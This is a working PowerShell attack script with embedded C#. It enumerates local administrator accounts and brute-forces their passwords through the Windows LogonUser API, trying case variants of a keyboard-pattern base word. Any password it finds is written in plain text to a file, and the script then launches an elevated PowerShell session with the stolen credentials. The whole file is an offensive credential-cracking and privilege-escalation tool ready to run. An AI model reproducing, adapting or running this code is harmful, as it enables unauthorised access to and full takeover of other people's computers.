Add-Type @"
using System;
using System.Runtime.InteropServices;
public class LogonCheck {
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool LogonUser(
        string lpszUsername, string lpszDomain, string lpszPassword,
        int dwLogonType, int dwLogonProvider, out IntPtr phToken);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr hObject);
    public static bool Check(string user, string domain, string pass, int logonType) {
        IntPtr hToken = IntPtr.Zero;
        bool ok = LogonUser(user, domain, pass, logonType, 0, out hToken);
        if (hToken != IntPtr.Zero) CloseHandle(hToken);
        return ok;
    }
}
"@

# --- Admin users via SID (locale independent) ---
$adminSid = "S-1-5-32-544"
$adminUsers = New-Object System.Collections.Generic.List[string]
try {
    $grp = Get-LocalGroup | Where-Object { $_.SID.Value -eq $adminSid }
    if ($grp) {
        Get-LocalGroupMember -Group $grp.Name -ErrorAction SilentlyContinue | ForEach-Object {
            $n = $_.Name.Split('\')[-1]
            if (-not $adminUsers.Contains($n)) { $adminUsers.Add($n) }
        }
    }
} catch {}
foreach ($fb in @("Administrator","Administrateur","Admin")) {
    if (-not $adminUsers.Contains($fb)) { $adminUsers.Add($fb) }
}
Write-Host "[Z] admin candidates: $($adminUsers -join ', ')" -ForegroundColor Cyan

# --- Generate passwords: 9 letters x case + tail ---
$base  = "zxcasdqwe"
$tails = @("2", "@")   # add '"' and [char]0x00B2 if needed
$candidates = New-Object System.Collections.Generic.List[string]
$n = $base.Length
$total = 1 -shl $n
for ($mask = 0; $mask -lt $total; $mask++) {
    $chars = New-Object char[] $n
    for ($i = 0; $i -lt $n; $i++) {
        $c = $base[$i]
        if (($mask -shr $i) -band 1) { $chars[$i] = [char]::ToUpper($c) }
        else                        { $chars[$i] = [char]::ToLower($c) }
    }
    $cv = -join $chars
    foreach ($t in $tails) { $candidates.Add($cv + $t) }
}
$candidates = $candidates | Sort-Object -Unique
Write-Host "[Z] password candidates: $($candidates.Count)" -ForegroundColor Cyan

# --- Optional: put known candidate first so we hit it fast ---
$quick = "zxcasdqwe2"
if ($candidates.Contains($quick)) {
    $candidates.Remove($quick)
    $candidates.Insert(0, $quick)
    Write-Host "[Z] prioritized: $quick" -ForegroundColor Yellow
}

$foundUser = $null
$foundPass = $null
foreach ($u in $adminUsers) {
    Write-Host "[Z] trying user: $u" -ForegroundColor Yellow
    $idx = 0
    foreach ($pwd in $candidates) {
        $idx++
        Write-Progress -Activity "Bruteforcing $u" -Status "$idx / $($candidates.Count)" -PercentComplete (($idx / $candidates.Count) * 100)
        if ([LogonCheck]::Check($u, ".", $pwd, 2) -or [LogonCheck]::Check($u, ".", $pwd, 3)) {
            $foundUser = $u
            $foundPass = $pwd
            Write-Host "`n[+] MATCH -> user: $u | pass: $pwd" -ForegroundColor Green
            break
        }
    }
    Write-Progress -Activity "Bruteforcing $u" -Completed
    if ($foundPass) { break }
}

if ($foundPass) {
    "user=$foundUser`npass=$foundPass" | Out-File -FilePath "found_password.txt" -Encoding UTF8
    Write-Host "[Z] SAVED -> found_password.txt" -ForegroundColor Green
    Write-Host "[Z] USER: $foundUser" -ForegroundColor Green
    Write-Host "[Z] PASS: $foundPass" -ForegroundColor Green

    # --- UAC escalation with found creds ---
    Write-Host "[Z] elevating..." -ForegroundColor Cyan
    try {
        $sec = ConvertTo-SecureString $foundPass -AsPlainText -Force
        $cred = New-Object System.Management.Automation.PSCredential("$env:COMPUTERNAME\$foundUser", $sec)
        Start-Process -FilePath "powershell.exe" -Credential $cred -Verb RunAs `
            -ArgumentList "-NoExit","-Command","Write-Host '[Z] elevated' -ForegroundColor Green; whoami; whoami /groups | findstr /i 'S-1-16-12288'"
    } catch {
        Write-Host "[!] RunAs failed: $($_.Exception.Message)" -ForegroundColor Red
        Write-Host "[Z] trying runas /user fallback..." -ForegroundColor Yellow
        Start-Process "runas.exe" -ArgumentList "/user:$env:COMPUTERNAME\$foundUser powershell.exe -NoExit"
    }
} else {
    Write-Host "[Z] not found among $($candidates.Count) variants" -ForegroundColor Red
    Write-Host "[Z] check: net accounts (lockout), Get-LocalUser (enabled?), tail chars" -ForegroundColor Yellow
}
